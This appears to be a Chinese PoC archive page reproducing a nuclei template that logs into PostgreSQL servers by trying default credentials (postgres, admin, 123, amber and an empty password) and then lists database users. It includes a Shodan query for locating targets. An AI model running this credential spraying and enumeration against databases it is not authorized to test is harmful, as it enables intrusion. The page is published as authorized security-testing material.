---
title: 'pgsql-list-users: PostgreSQL List Users'
cve: ''
severity: 高危
type: ''
vendor: postgresql
product: PostgreSQL
published: '2025-08-01'
poc: Public
language: yaml
source: https://github.com/projectdiscovery/nuclei-templates/blob/main/javascript/enumeration/pgsql/pgsql-list-users.yaml
biupoc_url: https://poc.biu.life/ti/N2ntqGpZVIDfOOW7g0EOFwrGjWhyrsB6nncXV8bKQKZRyVZXuJTyClPNxiSb83-2hLlVbgoG4HtnfdE
references:
- https://neon.com/postgresql/administration/list-users
- https://stackoverflow.com/questions/8926389/postgresql-user-listing
- https://www.postgresql.org/docs/8.0/user-manag.html
- https://www.strongdm.com/blog/postgres-list-users
- https://www.geeksforgeeks.org/postgresql/how-to-list-all-users-in-postgresql/
- https://www.baeldung.com/linux/postgresql-list-users
- https://www.dbvis.com/thetable/postgres-list-users-two-different-approaches/
- https://www.commandprompt.com/education/postgresql-list-users-databases-schemas-tables/
- https://www.geeksforgeeks.org/postgresql/postgresql-list-users/
- https://www.educative.io/answers/how-to-list-all-the-users-in-postgresql
---

# pgsql-list-users: PostgreSQL List Users

> 数据来源：[BiuPoC](https://poc.biu.life/ti/N2ntqGpZVIDfOOW7g0EOFwrGjWhyrsB6nncXV8bKQKZRyVZXuJTyClPNxiSb83-2hLlVbgoG4HtnfdE) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **影响产品**：PostgreSQL
- **收录日期**：2025-08-01
- **PoC 状态**：Public

## 描述

List users from Postgresql Database.

## PoC

```yaml
id: pgsql-list-users

info:
  name: PostgreSQL List Users
  author: pussycat0x
  severity: high
  description: |
    List users from Postgresql Database.
  reference:
    - https://github.com/swisskyrepo/PayloadsAllTheThings/blob/master/SQL%20Injection/PostgreSQL%20Injection.md#postgresql-list-users
  metadata:
    verified: true
    max-request: 8
    shodan-query: "product:\"PostgreSQL\""
  tags: js,network,postgresql,enum,authenticated,discovery
javascript:
  - pre-condition: |
      isPortOpen(Host,Port);
    code: |
      const postgres = require('nuclei/postgres');
      const client = new postgres.PGClient;
      connected =  client.ExecuteQuery(Host, Port, User, Pass, Db, "SELECT usename FROM pg_user");
      Export(connected);

    args:
      Host: "{{Host}}"
      Port: 5432
      User: "{{usernames}}"
      Pass: "{{password}}"
      Db: "{{database}}"

    payloads:
      usernames:
        - postgres
        - admin
      password:
        - postgres
        -
        - 123
        - amber
      database:
        - postgres

    attack: clusterbomb

    extractors:
      - type: json
        json:
          - '.Rows[].usename'
# digest: 4b0a00483046022100c7c676f112de53d4530e9dd6bab040faa7a23afb624cf4a2fa7c48e313f96ee0022100c12cb6c40164d2f3b92d01fa400bb05749261efc06a715cfc44b1e205c1ee32a:922c64590222798bb761d5b6d8e72950
```

独立文件：[`pocs/2025/2025_pgsql-list-users-postgresql-list-users.yaml`](../../pocs/2025/2025_pgsql-list-users-postgresql-list-users.yaml)


## 参考链接

- 来源：https://github.com/projectdiscovery/nuclei-templates/blob/main/javascript/enumeration/pgsql/pgsql-list-users.yaml
- https://neon.com/postgresql/administration/list-users
- https://stackoverflow.com/questions/8926389/postgresql-user-listing
- https://www.postgresql.org/docs/8.0/user-manag.html
- https://www.strongdm.com/blog/postgres-list-users
- https://www.geeksforgeeks.org/postgresql/how-to-list-all-users-in-postgresql/
- https://www.baeldung.com/linux/postgresql-list-users
- https://www.dbvis.com/thetable/postgres-list-users-two-different-approaches/
- https://www.commandprompt.com/education/postgresql-list-users-databases-schemas-tables/
- https://www.geeksforgeeks.org/postgresql/postgresql-list-users/
- https://www.educative.io/answers/how-to-list-all-the-users-in-postgresql
